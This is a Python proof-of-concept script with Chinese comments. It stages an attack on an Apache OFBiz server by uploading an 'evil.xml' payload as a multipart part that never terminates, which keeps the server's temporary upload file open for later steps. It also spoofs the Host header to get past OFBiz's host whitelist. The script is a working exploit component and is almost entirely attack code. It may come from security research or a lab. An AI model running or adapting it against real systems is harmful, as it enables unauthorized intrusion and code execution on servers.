#!/usr/bin/env python3
# 本机(Windows)执行: python stage.py
# 把本地 evil.xml 作为 multipart 文件部分发给 192.168.70.132:8443 的 OFBiz,
# 但不发送结束边界, socket 保持打开 -> 服务器侧 runtime/tmp/upload_*.tmp 的 fd 一直存活
import http.client, ssl, time, os

TARGET = "192.168.70.132"
PORT = 8443

here = os.path.dirname(os.path.abspath(__file__))
XML = open(os.path.join(here, "evil.xml"), "rb").read()
boundary = "----manualpoc83542"
head = ("--" + boundary + "\r\n"
        'Content-Disposition: form-data; name="uploadFile"; filename="evil.txt"\r\n'
        "Content-Type: text/xml\r\n\r\n").encode()
declared = len(head) + len(XML) + 4096 + 8000000   # 虚报长度, part 永不终止

conn = http.client.HTTPSConnection(TARGET, PORT,
                                   context=ssl._create_unverified_context(), timeout=90)
conn.putrequest("POST", "/sfa/control/main", skip_host=True)
# 关键: OFBiz 防 Host 头注入, 裸 IP 会被 500, 覆盖成白名单内的 localhost
conn.putheader("Host", f"127.0.0.1:{PORT}")
conn.putheader("Content-Type", "multipart/form-data; boundary=" + boundary)
conn.putheader("Content-Length", str(declared))
conn.endheaders()
conn.send(head)
conn.send(XML)
# multipart 解析器会扣押尾部 ~24 字节做边界预读, 补 4KB 换行把 XML 尾顶出磁盘缓冲
# (根元素后的空白是合法 XML)
conn.send(b"\n" * 4096)
print("[*] widget 已暂存, socket 挂起中 (fd 存活)", flush=True)
print("[*] 另开窗口做第 3、4 步; 此窗口保持运行", flush=True)
while True:                      # 每 30s 发一个换行保活 —— 落在根元素后, 仍是合法 XML
    time.sleep(30)
    try:
        conn.send(b"\n")
    except Exception:
        break
